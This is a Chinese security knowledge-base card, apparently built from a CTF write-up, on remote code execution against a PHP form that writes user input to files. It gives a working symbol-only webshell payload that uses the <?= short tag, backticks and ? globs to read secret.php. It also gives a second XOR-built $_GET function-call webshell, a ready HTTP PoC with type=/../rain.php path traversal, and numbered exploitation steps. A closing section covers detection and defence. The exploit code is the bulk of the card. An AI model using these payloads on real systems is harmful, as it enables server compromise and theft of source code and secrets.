---
id: web-php-rce-form-file-write-no-alnum-shorttag-backtick-glob-type-suffix-traversal
title: 表单写文件型无字母数字 webshell：message 限 40 字符只许符号、type 后缀可 ../ 穿越落盘 webroot；<?= 短标签 + 反引号 + shell ? 通配（/???/??? 即 /bin/cat）+ > 重定向到符号文件名读出源码
type: scenario
domain: web
path: web/php/rce
technique: form-file-write-no-alnum-shorttag-backtick-glob-type-suffix-traversal
tags:
- php
- rce
- webshell
- no-alnum
- short-tag
- backtick
- glob
- file-write
- path-traversal
- filter-bypass
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1451
  verified_at: '2026-12-21T03:18:48+08:00'
  notes: 已对照原文核对：表单 message≤40 禁字母数字、type 后缀 ../ 穿越（图04 显示 message=Rai4over&type=/../rain.php 写入 human_message/<hash>/../rain.php）、<?= 短标签（PHP5.4+ 恒可用）、反引号+/???/??? 通配→/bin/cat、>~!@ 重定向下载、整串异或 _GET 变体（原文 PS）均与原文一致；原文图 05 的 flag 与 salt 未入卡。原文无版本号无 CVE，affected_versions 留空正确；domain=web 等于 path 第一段 web/php/rce；非 DoS。dedup：与 eval 场景短标签反引号 glob 卡（cos 0.888）差异成立（写文件落盘 vs eval），与自增写文件 webshell 卡构造不同，并列保留。
url: /docs/web/php/rce/web-php-rce-form-file-write-no-alnum-shorttag-backtick-glob-type-suffix-traversal/
draft: false
kb_aliases:
- 表单写入 无字母数字 webshell
- 40 字符 无字母数字 短标签 反引号
- type 后缀 跨目录 写 webshell
- <?= 短标签 写文件 webshell
- 符号文件名 重定向 读文件
- 无数字无字母 webshell
- 无字母数字 整串异或 _GET webshell
---

## 一句话结论

当某表单把 `message` 原样写进文件、后缀由 `type` 参数拼接（可 `../` 穿越）且对 `message` 只做「≤40 字符、不许字母数字」的过滤时，提交 35 字符的纯符号 payload `<?=$_=`/???/??? ../??????.???>~!@`;`：`<?=` 短标签（PHP ≥5.4 恒可用）等价 `<?php echo`，反引号执行 shell，`?` 通配让 `/???/???` 展开为 `/bin/cat`、`../??????.???` 展开为 `../secret.php`，`>~!@` 把输出重定向到符号名文件；再把 `type` 设为 `/../rain.php` 让文件穿越落到 webroot，访问该 php 执行命令，再下载 `~!@` 即可读到源码/flag。

## 原理

- **写入 sink 与 type 穿越**：两个功能页都提供留言表单，提交 `message`（写入内容）与 `type`（文件后缀）。服务端把内容写到 `…/<随机 hash>/<文件>.<type>` 形态的路径（原文响应直接回显 `Saved in <消息目录>/<hash>/../rain.php`）。`type` 未过滤 `/`、`..`，`type=/../rain.php` 让落盘路径上卷一层成为 `<消息目录>/rain.php`，位于 webroot 可被 HTTP 访问。
- **过滤**：`message` 长度 ≤40；一个页面只允许「非数字和非字母」（符号区），另一个只允许「数字和字母」（字母区）。这里走符号区——**没有数字**，所以 `%20` 这类编码不能用（含数字），要空格只能直接写空格（空格是符号）。
- **`<?=` 短标签**：`<?php` 含字母过不了过滤；`<?` 短标签在 `short_open_tag=Off` 时不解析；`<?=` 是 `<?php echo` 的短标签，**PHP 5.4 起无论 short_open_tag 如何都可用**。文件以 `<?=` 开头即可进入 PHP 执行，不需要像 eval 场景那样先 `?>` 关闭原标签。
- **反引号 + shell glob 拼命令**：`<?=$_=`/???/??? ../??????.???>~!@`;`（35 字符）里，反引号是 shell 执行运算符；shell 执行前做路径名展开，`?` 匹配任意单字符，故 `/???/???` → `/bin/cat`，`../??????.???` → `../secret.php`（PHP 进程 cwd 为 webshell 所在的消息目录，上一级即 webroot 的 `secret.php`）。`$_=` 只是让 `<?=` 后面的表达式合法（赋值结果被 echo，命令输出已被重定向所以为空）。
- **重定向到符号文件名**：`>~!@`（或 `>@#$`）把 `cat` 输出写进同目录的符号名文件，文件内容就是 secret.php 源码（含 flag 与 `$salt`），用 HTTP 直接下载该文件即可，不用让命令回显。
- **为什么整串成立**：把命令输出落盘而不是回显，绕开了「反引号输出里出现的不是字母数字」问题——payload 本身只需通过写入时的字符黑名单，不被任何语义检查。
- **变体（原文 PS）：整串异或的无字母数字 webshell**。同样满足 ≤40 且全符号：`<?=$_="`{{{"^"?<>/";${$_}[_](${$_}[__]);`（40 字符）。`"`{{{" ^ "?<>/"` 两串等长符号逐字节异或得 `_GET`（0x60^0x3F=`_`、0x7B^0x3C=`G`、0x7B^0x3E=`E`、0x7B^0x2F=`T`），`${$_}` 即 `${"_GET"}` 即 `$_GET`，`${$_}[_](${$_}[__])` 等价 `$_GET['_']($_GET['__'])`——再用 `?_=system&__=<命令>` 调用任意函数。无需逐字节异或拼接，两串直接整串异或即可。

## 触发条件

- 表单/接口把用户可控内容写入可被 Web 访问的 PHP 文件，后缀或路径片段由另一参数拼接且未过滤 `..`、`/`；
- 对内容只做字符黑名单（无字母数字）与长度上限（原文 40），没有语义/函数名检测；
- PHP ≥5.4（`<?=` 恒可用）；反引号/`shell_exec` 未被 `disable_functions` 禁用；存在可被 glob 展开的路径（如 `/bin/cat`）且目标文件路径能用 `?` 表达；
- 允许字符集包含 `$ _ = ` ; < ? > / . ~ ! @`、空格等符号且不含数字依赖。

## 利用步骤

1. 先通过 host 校验进入受限页面（见关联卡），拿到带写入表单的「符号区」页。
2. POST 提交：`message=<?=$_=`/???/??? ../??????.???>~!@`;&type=/../rain.php`。
3. 响应回显落盘路径（原文 `<消息目录>/<hash>/../rain.php`），确认文件已落到 webroot 下。
4. 访问 `<消息目录>/rain.php`：反引号里的 shell 执行 `cat ../secret.php > ~!@`。
5. 访问 `<消息目录>/~!@` 下载，读出 secret.php 源码 / flag / `$salt`。
6. 若 `../secret.php` 不存在或 cwd 判断有误：用 `??????.???`/`*` 之类 glob 列目录，或按回显路径调整 `../` 层数。
7. 备选：提交整串异或 payload，然后 `?_=system&__=cat /flag` 之类调用函数。

## PoC

```http
POST /<符号区页面>.php HTTP/1.1
Host: 203.0.113.10
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<已通过 host 校验的会话>

message=<?=$_=`/???/??? ../??????.???>~!@`;&type=/../rain.php
```

```http
GET /<消息目录>/rain.php HTTP/1.1
GET /<消息目录>/~!@ HTTP/1.1
```

整串异或备选 payload（40 字符，全符号）：

```php
<?=$_="`{{{"^"?<>/";${$_}[_](${$_}[__]);
// 等价：$_GET['_']($_GET['__'])；请求 ?_=system&__=id
```

## 变体与关联

- 同原语（`<?=` + 反引号 + glob）的 eval 场景：[[web-php-rce-eval-no-alnum-shorttag-backtick-glob-cat-read-file]]（无需上传，`?><?=` 开头，黑名单含 `$`/`_`、≤35、直接读 /flag）；[[web-php-rce-eval-no-alnum-shorttag-backtick-glob-tmp-upload]]（需同请求上传临时文件）。本卡是**写文件落盘**场景：无 eval，字符集是「禁数字禁字母」（放宽 `$`/`_`），并多出 `type` 后缀穿越。
- 同为写文件型无字母数字 webshell：[[web-php-rce-no-alnum-self-increment-webshell-file-write]]（用自增长字符拼 `$_GET['_']($_GET['__'])`，需 `$ _ [ ] . = ; ( ) ' +`）；本卡用反引号 + glob 一个表达式读完文件，两者构造完全不同。
- XOR 变体相关：[[web-php-rce-no-alnum-variable-variable-xor-short-webshell]]（高字节异或 + `${}`/`{}` 下标）、[[web-php-rce-no-alnum-xor-encoded-string-construction]]（`%01^`` 逐字节拼 assert）、[[web-php-rce-no-alnum-backtick-tilde-get-interpolation]]（取反插值）；本卡是「两串等长可打印符号整串异或出 `_GET`」的最短写法。
- 上游入口：[[web-php-parse-url-request-uri-host-absolute-form-request-line-bypass]]（同一原文里用绝对 URI 请求行过 host 校验后才拿到表单）。
- 边界：`disable_functions` 禁反引号/shell_exec 则反引号法失效（可换 XOR 变体）；`open_basedir` 可能限制 `cat` 目标；`type` 若被白名单化或落盘目录不可 Web 访问则此链断开。

## 检测与防御

- 检测：写入内容含 `<?=`、反引号、`???/` glob、`>` 重定向；`type`/后缀参数含 `..` 或 `/`；webroot 下出现符号名文件（`~!@` 之类）或非预期 `rain.php` 型新文件。
- 防御：文件后缀白名单化并禁止路径分隔符；落盘目录移出 webroot、禁用 PHP 解析；对写入内容做语义检测（不只看字符黑名单），检测 `<?=`/反引号；`disable_functions` 覆盖 `shell_exec`/反引号并配 `open_basedir`。
